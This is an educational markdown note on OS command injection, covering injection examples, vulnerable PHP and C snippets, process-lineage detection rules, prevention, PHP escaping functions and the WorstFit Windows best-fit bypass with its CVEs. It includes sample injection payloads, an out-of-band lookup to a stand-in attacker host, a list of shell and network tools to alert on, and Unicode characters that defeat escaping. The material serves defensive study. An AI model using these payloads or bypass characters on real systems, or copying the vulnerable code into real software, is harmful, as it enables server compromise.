# OS Command Injection

OS Command Injection (also known as shell injection) is a **critical security vulnerability** that allows an attacker to execute arbitrary operating system commands on the server running a vulnerable application.

This happens when an application dynamically constructs system commands using **user-controlled input** without properly validating or sanitizing it. Attackers can then inject malicious commands, leading to potentially full system compromise, data leaks, and pivoting to other internal network systems.

## How OS Command Injection Works

Example:

- A web application allows checking stock status via URL parameters:

```bash
https://insecure-website.com/stockStatus?productID=381&storeID=29
```

- The server runs a shell command like:

```bash
stockreport.pl 381 29
```

- If no input validation is done, an attacker might inject input like:

```bash
381 & echo hacked &
```

- The command becomes:

```bash
stockreport.pl 381 & echo hacked & 29
```

### This executes three commands:

- The original command (likely failing)
- The injected `echo hacked` command, which returns "hacked"
- The last argument `29` treated as a command, causing an error

## Common OS Command Injection Techniques

- Using **shell metacharacters** such as:
    - `&`, `&&`, `;`, `|`, `||` (command separators)
    - Backticks ````` or `$()` for command substitution on Unix-based systems
- Injecting delays for detection (`ping -c 10 127.0.0.1`) in blind injection
- Redirecting outputs to files to later retrieve (`whoami > /var/www/static/output.txt`)
- Out-of-band data exfiltration (OAST) via DNS lookups like `nslookup attacker.com`

## Useful Commands for Testing

| Purpose | Linux Command | Windows Command |
| :-- | :-- | :-- |
| Current user | `whoami` | `whoami` |
| OS details | `uname -a` | `ver` |
| Network config | `ifconfig` | `ipconfig /all` |
| Network connections | `netstat -an` | `netstat -an` |
| Running processes | `ps -ef` | `tasklist` |

## Practical Examples

### Vulnerable PHP example

```php
<?php
$file = $_GET['filename'];
system("rm $file");
?>
```

A request to:

```http
http://example.com/delete.php?filename=test.txt; id
```

would run `rm test.txt` and then `id`, leaking user info.

### Vulnerable C example

```c
char command[256];
strcat(command, "time ./");
strcat(command, argv[1]);
system(command);
```

If `argv` is `myprog; ls`, then `ls` executes unexpectedly.



## Detection

The defining property of command injection is that a successful attack makes the web tier **spawn a process**, which is behaviour it otherwise never exhibits. Detection should be built on that fact rather than on payload matching.

- **Process lineage — the primary rule.** Alert on any child process of `httpd`, `nginx`, `php-fpm`, `w3wp`, `java` or `node` whose image is a shell or a network tool: `sh`, `bash`, `cmd.exe`, `powershell.exe`, `curl`, `wget`, `nc`, `python`, `perl`. Linux auditd or eBPF; Windows Sysmon Event ID 1. This fires on the first success, requires no signature, and survives every encoding trick — because the child process *is* the attacker's objective.

- **Outbound connections from the web tier.** Blind injection is confirmed out of band, and payloads are staged by download. A web server making a DNS query for an unfamiliar domain, or opening an outbound socket, is high signal — the legitimate egress list for a web tier is short and stable.

- **Reconnaissance commands.** `whoami`, `id`, `uname -a`, `hostname`, `ip a`, `cat /etc/passwd`, `net user`. As children of a web process these confirm exploitation rather than probing.

- **Shell metacharacters in request parameters.** `;`, `|`, `&&`, `` ` ``, `$(`, `%0a`, `${IFS}`. Worth having at the WAF for the probing phase, but secondary: legitimate free-text carries these, and encoding defeats naive matching.

- **Response-time outliers.** `sleep 10` and `ping -c 10` are how blind injection is confirmed. A parameter whose response time jumps to a round number of seconds is under test.

- **New executable files under the document root.** Web shells persist as `.php`/`.aspx`/`.jsp` files. File-integrity monitoring on the served tree is cheap and catches the step after exploitation.

> [!note]
> **What normal traffic looks like.** Applications that legitimately shell out — ImageMagick, `wkhtmltopdf`, backup and cron jobs — produce exactly the parent/child pairs the primary rule matches. Inventory them and allow-list those specific pairs; the list is short, changes rarely, and everything outside it deserves investigation.

---

## Prevention Strategies

1. **Avoid calling OS commands directly with user input.** Use language-native functions or APIs when possible.
2. **Input validation:** Use a whitelist approach — accept only expected safe inputs (e.g., numeric IDs or alphanumeric strings).
3. **Sanitization/escaping:** Be cautious; escaping alone is error-prone and often bypassed by attackers.
4. **Use parameterized execution methods** if available, which do not invoke a shell (e.g., Java's `Runtime.exec(String[])` instead of `Runtime.exec(String)`).
5. **Limit privileges:** Run applications with the least privilege necessary to reduce impact.


## OS Command Injection and PHP Program Execution Functions

OS command injection occurs when applications invoke system commands with untrusted user input without proper validation or sanitization. PHP offers many functions to execute external commands, but improper use can lead to critical vulnerabilities.

### Common PHP Functions for Executing OS Commands

| Function | Description | Output Handling |
| :-- | :-- | :-- |
| `exec()` | Executes an external program. Returns the last line of output; can also fill an output array. | Output returned as string |
| `passthru()` | Executes an external program and outputs raw data directly to the browser (useful for binary data). | Direct output |
| `system()` | Executes an external program, outputs the result, and returns the last line as a string. | Output displayed and returned |
| `shell_exec()` | Executes a command via shell and returns the complete output as a string. | Output returned as string |
| ```command``` | Shell execution operator. Executes command and returns full output. | Output returned as string |
| `proc_open()` | Opens a process with open file pointers for stdin, stdout, and stderr, used for advanced process control. | Provides process resource |
| `proc_close()` | Closes a process opened by `proc_open()` and returns the exit code. | Returns exit status |
| `proc_terminate()` | Terminates a process opened by `proc_open()`. | No output |
| `proc_get_status()` | Retrieves information about a running process opened by `proc_open()`. | Returns array with process info |

### Escaping and Sanitizing Inputs

- **`escapeshellarg()`**: Escapes a string for use as a shell argument by wrapping it in single quotes and escaping any existing single quotes inside the string.
    - Use this when passing user input as a parameter to shell commands to reduce injection risk.
    - Caveat: It does not prevent all command injection—some commands (like `tar`, `nmap`) interpret special characters or options, so additional validation is needed.
- **`escapeshellcmd()`**: Escapes shell metacharacters in a string but is less comprehensive than `escapeshellarg()`. Mainly used before passing an entire command to execution functions.
- On **Windows**, escaping is more complex due to cmd.exe parsing rules. `escapeshellarg()` replaces problematic characters like `%` and `!` with spaces and uses double quotes instead of single quotes.


### Example Usage

```php
<?php
// Vulnerable example without escaping (risk of OS command injection)
$input = $_GET['filename'];
system("rm $input");

// Safer example with escaping
$escapedInput = escapeshellarg($_GET['filename']);
system("rm $escapedInput");
?>
```

In the safer example, `escapeshellarg()` ensures the filename is treated as a single argument, preventing injection of extra commands.


### Important Notes from PHP Manual

- If PHP is chrooted without `/bin/sh`, OS commands might not execute as expected.
- `escapeshellarg()` may strip or alter non-ASCII characters depending on system locale settings—set locale correctly (`setlocale(LC_CTYPE, "en_US.UTF-8")`) for UTF-8 safety.
- Some applications interpret arguments starting with hyphens as options; use `--` to separate arguments from options when supported (e.g., `tar cf archive.tar -- file1 file2`).
- Serialized objects or binary data should be base64-encoded before passing to shell commands because of null byte issues.
- For Windows, additional escaping functions (`escape_win32_argv()`, `escape_win32_cmd()`) exist to properly escape arguments for the Windows shell and API.


### WorstFit: Windows Best-Fit conversion defeats escaping after the fact

Every escaping function above — `escapeshellarg()`, `escapeshellcmd()`, and their equivalents in other languages (Python's `subprocess.list2cmdline`) — assumes escaping is the *last* transformation applied to a string before the OS parses it as a command line. On Windows that assumption is false, and Orange Tsai and splitline (blog.orange.tw, January 2025) showed exactly why, in research they named **WorstFit**.

**The mechanism.** Windows APIs that accept a "wide" (UTF-16) command line but hand it to an ANSI-only process — `WideCharToMultiByte`, and internally `RtlUnicodeStringToAnsiString` — perform a **Best-Fit** charset conversion when a character has no representation in the target ANSI code page: instead of failing or substituting a fixed placeholder, Windows silently maps the character to whichever byte "looks similar" in that code page. Applied to a whole string, this can rewrite entire words: `√π⁷≤∞` becomes `vp7=8`. Critically, **this conversion happens after** your application has already built and escaped the wide-character command line — the escaping function correctly quoted or neutralised every metacharacter it could see, and then the OS silently manufactures a *new* metacharacter out of a character your escaping function never considered dangerous, because at escaping time it wasn't one.

A program does not need to call `GetCommandLineA` itself to be exposed: the C runtime's `mainCRTStartup` (in `ucrtbase.dll`) calls it automatically for any plain `int main()`, so best-fit conversion is baked into the startup path of an ordinary compiled binary.

**Substitution table (the characters that matter for injection):**

| Unicode character | Converts to | Code page(s) |
|---|---|---|
| Fullwidth quotation mark U+FF02 (`＂`) | `"` | 874 (Thai) and the 125x family (1250-1258) — does *not* convert on the CJK pages 932/936/949/950, which is why the Yen/Won substitutions below stand in for it there |
| Fullwidth reverse solidus U+FF3C (`＼`) | `\` | 874, 125x family, 932 (Japanese), 949 (Korean) |
| Fullwidth solidus U+FF0F (`／`) | `/` | 874, 932 (Japanese), 949 (Korean) |
| Yen sign ¥ U+00A5 | `\` | 932 (Japanese) only |
| Won sign ₩ U+20A9 | `\` | 949 (Korean) only |
| Soft hyphen U+00AD | `-` | 932 / 936 / 950 |

**Why this breaks escaping specifically, not just filtering.** A filter that blocks the literal ASCII `"` character is bypassed the same way any Unicode-confusable bypass works. But `escapeshellarg()`-style escaping is different: it *does* correctly quote every ASCII quote or backslash it sees — the bug is that the fullwidth or currency-symbol lookalike is not a quote or backslash *at the time escaping runs*, and only becomes one milliseconds later when the OS performs best-fit conversion on the already-escaped, already-safe-looking string. No amount of tightening the escaping function's ASCII character set closes this, because the dangerous byte does not exist yet when escaping happens.

**Confirmed real-world impact (four CVEs):**

- **CVE-2024-4577** (PHP-CGI) — the soft hyphen U+00AD survives PHP's post-2012 dash-rejection filter (added after CVE-2012-1823) because that filter only checks for the literal ASCII `-`; best-fit conversion under a CJK code page then turns the soft hyphen into a literal `-`, reconstituting the original `?-s` source-disclosure/RCE query-string bug that filter was supposed to have closed for good.
- **CVE-2024-45720** (Apache Subversion `svn.exe`, reached via RStudio's SVN integration) — a malicious repository folder name pops calculator with a single click in the RStudio UI.
- **CVE-2024-49026** (Microsoft Excel) — the only submission MSRC accepted, on the third resubmission attempt: a fullwidth-quote/fullwidth-slash filename argument-injection reached through Windows file-open associations (`ftype`/`assoc`) that leaks NTLM credentials via a UNC path.
- **CVE-2024-8067** (Perforce `p4.exe`).

**Broader attack classes beyond OS command injection**, documented in the same research: Filename Smuggling (a poisoned filename converts differently depending on which component reads it — demonstrated as a VM-escape file overwrite in Cuckoo Sandbox running Python 2.7, chained into a Flask debugger PIN RCE); Argument Splitting (a single argument best-fit-converts into what the receiving program parses as multiple arguments — shown against ElFinder's `tar.exe` invocation, `openssl.exe -engine`, TortoiseGit's bundled `plink.exe`, and `wget.exe --use-askpass`); and Environment Variable Confusion (`PATH_INFO` ambiguity in Apache HTTPd on IIS, yielding LFI).

**Vendor response was mixed and is worth recording plainly rather than assuming a fix landed.** PuTTY fixed `plink.exe`. curl declined to treat it as their bug ("the application embedding curl is the victim here, not the responsible party" — though Microsoft's own curl port, which uses `wmain()` rather than `main()`, is not affected). Perl's maintainers characterised it as "more like a Microsoft bug." MSRC itself stated the underlying best-fit conversion behaviour "does not qualify" as a vulnerability in its own right — only the four CVEs above, each a concrete exploitable instance in a specific product, were accepted and fixed. `tar.exe`, `rasphone.exe`, and `psql.exe` reports were declined. wkhtmltopdf is end-of-life. GNU Wget never responded. Oracle Java is listed as pending at time of publication.

> [!warning] This qualifies the "Escaping and Sanitizing Inputs" guidance above
> `escapeshellarg()`/`escapeshellcmd()` remain necessary, but on a Windows target they are **not sufficient on their own** to guarantee a wide-character command line survives intact to the ANSI-only process that ultimately parses it. Which characters convert depends on the active code page, and CJK pages (932/936/949/950) are not the only ones affected — the fullwidth quote, backslash, and solidus also convert under 874 (Thai) and the 125x family. Treat the substitution-table characters above as additional metacharacters your filter or allow-list must reject on whichever code page is active — the OS will manufacture the equivalent ASCII metacharacter for you regardless of what escaping already ran.

### Best Practices to Prevent OS Command Injection in PHP

- **Avoid shell execution whenever possible.** Use PHP built-in functions or libraries with native functionality.
- If external commands are necessary, **always validate input using a whitelist** of allowed characters or values.
- Use **`escapeshellarg()` for individual arguments** and **`escapeshellcmd()` for entire command strings.**
- Use command option separators like `--` for commands that support it to avoid malicious options injection.
- Consider **running processes with least privileged users** to reduce impact.
- Review environment and chroot settings to ensure commands execute correctly but securely.
- For complex scenarios, use `proc_open()` with careful management of stdin/stdout and process control.

## Summary

OS Command Injection enables attackers to run unauthorized commands on a server, potentially gaining full control. Mitigation requires strong input validation, avoiding direct command execution with user input, and adopting safer alternatives. Awareness and secure coding practices are vital in preventing this critical vulnerability.

## References and Further Reading
- [PHP Manual - exec() and related functions](https://www.php.net/manual/en/ref.exec.php)
- [escapeshellarg()](https://www.php.net/manual/en/function.escapeshellarg.php)
- [escapeshellcmd()](https://www.php.net/manual/en/function.escapeshellcmd.php)
- [proc_open()](https://www.php.net/manual/en/function.proc-open.php)
- [System command injection - OWASP](https://owasp.org/www-community/attacks/Command_Injection)
- [What is OS Command Injection - PortSwigger](https://portswigger.net/web-security/os-command-injection)
- [PortSwigger - What is OS command injection, and how to prevent it?](https://portswigger.net/web-security/os-command-injection)
- [OWASP - Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [PHP exec manual](https://www.php.net/manual/en/book.exec.php)
- [Orange Tsai and splitline — WorstFit: Unveiling Hidden Transformers in Windows ANSI](https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-in-windows-ansi/)


This markdown covers the key concepts, examples, preventive measures, and resources for understanding OS Command Injection with updated information. If needed, more code examples or technical deep dives can be provided.

## Related
- [[Practical-Labs/Lab-Unicode-Normalization-Bypass|Lab: Unicode Normalization Bypass]] — hands-on lab exercising this technique end to end.
- [[Injection/Unicode-Normalization-Attacks|Unicode Normalization Attacks]] — the WorstFit best-fit collapse is one instance of the broader confusable-character normalization-differential class documented there.
- [[OS-Command-Injection-Example]] — worked example
- [[Blind-OS-Command-Injection-Example]] — blind variant walkthrough
- [[Command-Injection-Payload]] — payload hub and post-execution catalogue.
- [[Command-Injection-Separators]] — the separator and substitution set across shells, with the `cmd.exe` and PowerShell differences.
- [[Command-Injection-Filter-Bypass]] — defeating metacharacter and keyword blocklists.
- [[Blind-Command-Injection-Payloads]] — timing, out-of-band and file-write confirmation when there is no output.
- Remote-Code-Execution-to-Reverse-shell — escalate to an interactive shell
- [[Web-Application-Penetration-Test]] — web testing hub
- Command Injection in APIs — the same sinks reached through JSON fields and API parameters, with OpenAPI-driven discovery.
